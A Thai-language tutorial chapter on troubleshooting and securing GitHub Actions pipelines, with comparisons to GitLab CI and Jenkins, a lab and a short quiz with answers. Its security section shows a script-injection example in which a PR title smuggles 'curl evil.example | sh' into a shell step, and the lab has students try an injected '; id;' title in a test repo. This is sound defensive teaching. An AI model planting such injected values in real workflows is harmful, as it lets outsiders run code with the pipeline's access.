# 5.5 แก้ปัญหา ความปลอดภัย และเครื่องมืออื่น

**จบตอนนี้ทำได้:** หาสาเหตุที่ pipeline แดงได้เอง ปิดช่องโหว่ที่พบบ่อย และย้ายไปใช้ GitLab CI หรือ Jenkins ได้

## ไล่ปัญหา pipeline แดง

1. เปิด run ที่แดง → job ที่แดง → step ที่แดง
2. อ่าน error **ตัวแรก** ไม่ใช่บรรทัดสุดท้าย ที่เหลือมักเป็นผลตามมา
3. รันคำสั่งเดียวกันบนเครื่องตัวเอง ถ้าพังเหมือนกันก็แก้ที่เครื่องได้เลย
4. ถ้าเครื่องเราผ่านแต่ CI ไม่ผ่าน ให้เทียบ: เวอร์ชันภาษาและ dependency, ไฟล์ที่ลืม commit, ตัวแปรหรือ secret ที่ขาด, ตัวพิมพ์เล็กใหญ่ของชื่อไฟล์ (Linux แยก แต่ Mac และ Windows มักไม่แยก)
5. ยังไม่เจอ ให้เปิดโหมดละเอียดตอนกด Re-run โดยเลือก **Enable debug logging**

| อาการ | สาเหตุที่พบบ่อย |
|---|---|
| workflow ไม่เริ่มเลย | ไฟล์ไม่อยู่ใน `.github/workflows/`, YAML ผิด, `on` หรือ `paths` ไม่ตรง |
| `No such file or directory` | ลืม checkout หรือ `working-directory` ผิด |
| `Permission denied` ตอนรัน script | ไฟล์ไม่มีสิทธิ์รัน ใช้ `git update-index --chmod=+x <ไฟล์>` |
| `403` หรือ `denied` ตอน push image | ขาด `packages: write` หรือ package นั้นไม่ได้ผูกกับ repo |
| secret ว่างเปล่า | ชื่อผิด, อยู่คนละ environment, หรือ PR มาจาก fork |
| ผ่านบ้างไม่ผ่านบ้าง | flaky test หรือไม่ได้รอให้ service พร้อม |
| เครื่องเราผ่าน CI ไม่ผ่าน | ไม่ได้ระบุเวอร์ชัน dependency |

ตรวจ YAML ก่อน push ด้วย [actionlint](https://github.com/rhysd/actionlint) จับชื่อ context ผิดและปัญหาใน shell script ได้

## ความปลอดภัย

pipeline ถือสิทธิ์เข้าถึงโค้ด, registry และ server จึงเป็นเป้าโจมตีที่คุ้มค่า

### 1. ระบุ action ด้วย commit SHA

`actions/checkout@v7` ใช้ tag ซึ่งเจ้าของหรือผู้ที่เจาะบัญชีเจ้าของได้ **ย้ายไปชี้โค้ดอื่นได้** เคยเกิดขึ้นจริงกับ `trivy-action` เมื่อมีนาคม 2026 ([กรณีศึกษา](../11-devsecops.md#111-กรณีศึกษา-เครื่องมือความปลอดภัยถูกเจาะเสียเอง)) ส่วน SHA เปลี่ยนไม่ได้

หา SHA จากหน้า release ของ action หรือใช้คำสั่งนี้ ถ้ามีบรรทัดที่ลงท้าย `^{}` ให้ใช้บรรทัดนั้น

```bash
git ls-remote --tags https://github.com/actions/checkout 'v7.0.1*'
```

เขียนเลขเวอร์ชันเป็น comment ไว้ข้างหลัง แล้วให้ Dependabot เปิด PR อัปเดตให้

### 2. ให้สิทธิ์น้อยที่สุด

`permissions: contents: read` ที่ระดับบนสุด แล้วเพิ่มเฉพาะ job

### 3. ไม่เอาข้อความจากคนนอกไปวางใน shell

```yaml
# อันตราย: ชื่อ PR อย่าง  a"; curl evil.example | sh; "  จะกลายเป็นคำสั่ง
- run: echo "${{ github.event.pull_request.title }}"

# ปลอดภัย: shell เห็นเป็นข้อความธรรมดา
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "$TITLE"
```

ปัญหานี้เรียกว่า **script injection** เกิดเพราะ `${{ }}` ถูกแทนค่าก่อนที่ shell จะเริ่มอ่าน

### 4. เรื่องอื่นที่ต้องระวัง

- **`pull_request_target`** รันด้วยสิทธิ์สูงและเห็น secret ห้ามใช้คู่กับการ checkout โค้ดจาก PR
- **Self-hosted runner กับ repo สาธารณะ** GitHub แนะนำว่าแทบไม่ควรใช้เลย เพราะใครก็เปิด PR ให้โค้ดของเขารันบนเครื่องเราได้
- **Cloud key** ใช้ OIDC แทน key ถาวร (บท 6)
- secret ที่หลุดใน log ให้ **ยกเลิกทันที** การลบ log ไม่พอ

ที่มา: [GitHub: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)

## เทียบกับ GitLab CI และ Jenkins

หลักเหมือนกัน ต่างที่ชื่อเรียก

| แนวคิด | GitHub Actions | GitLab CI | Jenkins |
|---|---|---|---|
| ไฟล์ | `.github/workflows/*.yml` | `.gitlab-ci.yml` | `Jenkinsfile` |
| เครื่องที่รัน | runner | runner | agent |
| เลือกเครื่อง | `runs-on` | `tags` | `agent` |
| จัดลำดับ | `needs` | `stages` หรือ `needs` | `stages` เรียงตามที่เขียน |
| เงื่อนไข | `if` | `rules` | `when` |
| คำสั่ง | `run` | `script` | `sh` |
| ทำหลังจบ | `if: failure()` / `always()` | `after_script`, `when: on_failure` | `post` |
| commit SHA | `github.sha` | `$CI_COMMIT_SHA` | `env.GIT_COMMIT` |
| ของสำเร็จรูป | action | component, `include` | plugin, shared library |

### GitLab CI

```yaml
stages: [test, build]

test:
  stage: test
  image: python:3.13-slim
  script:
    - pip install -r requirements-dev.txt
    - ruff check .
    - pytest -q

image:
  stage: build
  image: docker:29
  services: ["docker:29-dind"]
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  script:
    - echo "$CI_REGISTRY_PASSWORD" | docker login "$CI_REGISTRY" -u "$CI_REGISTRY_USER" --password-stdin
    - docker build --build-arg APP_VERSION="$CI_COMMIT_SHA" -t "$CI_REGISTRY_IMAGE:$CI_COMMIT_SHA" .
    - docker push "$CI_REGISTRY_IMAGE:$CI_COMMIT_SHA"
```

- job ใน stage เดียวกันทำพร้อมกัน stage ถัดไปรอ stage ก่อนหน้า
- GitLab ดึงโค้ดให้เอง ไม่ต้องมีขั้น checkout
- `dind` คือ Docker-in-Docker เปิด Docker อีกตัวให้ job ใช้ build runner ต้องเปิดโหมด privileged
- ตัวแปร `CI_REGISTRY_*` GitLab เตรียมให้

อ่านต่อ: [Migrate from GitHub Actions](https://docs.gitlab.com/ci/migration/github_actions/)

### Jenkins

```groovy
pipeline {
  agent any
  stages {
    stage('Test') {
      steps { sh 'ruff check . && pytest -q' }
    }
    stage('Build') {
      when { branch 'main' }
      steps { sh 'docker build -t demo:${GIT_COMMIT} .' }
    }
  }
  post {
    failure { echo 'pipeline ไม่ผ่าน' }
  }
}
```

Jenkins ต้องติดตั้งและดูแล server เอง มี plugin มาก และต้องคอยอัปเดต ยังพบในองค์กรที่มีระบบเดิม ([Pipeline syntax](https://www.jenkins.io/doc/book/pipeline/syntax/))

ตัวอย่าง GitLab CI และ Jenkins ในตอนนี้เขียนตามเอกสาร **ยังไม่ได้รันจริง** ส่วน Jenkins ที่รันจริงพร้อม lab อยู่ในตอน [5.6](6-jenkins-start.md)–[5.8](8-jenkins-operate.md)

## Lab

1. ให้เพื่อนแก้ workflow ให้พังหนึ่งจุดโดยไม่บอก แล้วหาให้เจอจาก log
2. สร้าง workflow ที่มี script injection ใน repo ทดลอง ใช้ชื่อ PR `"; id; "` ดูผล แล้วแก้ให้ปลอดภัย
3. สมัคร GitLab แล้วทำ pipeline ของ `demo` ให้ผ่าน
4. ไล่ workflow ของตัวเองทีละ job เขียนว่าถือสิทธิ์อะไร และถ้าถูกเจาะจะเสียหายแค่ไหน

## เช็กความเข้าใจ

1. test ผ่านบนเครื่องเราแต่ไม่ผ่านใน CI จะตรวจอะไรบ้าง
2. ทำไมส่งค่าผ่าน `env:` จึงกัน script injection ได้
3. `needs` ของ GitHub ใกล้กับอะไรใน GitLab

<details><summary>เฉลย</summary>

1. เวอร์ชันภาษาและ dependency, ไฟล์ที่ลืม commit, ตัวแปรที่ขาด, ตัวพิมพ์ของชื่อไฟล์
2. shell ได้รับเป็นค่าของตัวแปร จึงไม่ตีความเป็นคำสั่ง ส่วน `${{ }}` ใน `run` ถูกแทนลงในตัว script ก่อน
3. `needs` เช่นกัน หรือใช้ `stages` เมื่อจัดลำดับเป็นชุด
</details>

[← 5.4](4-deploy.md) · [ถัดไป: 5.6 Jenkins →](6-jenkins-start.md)
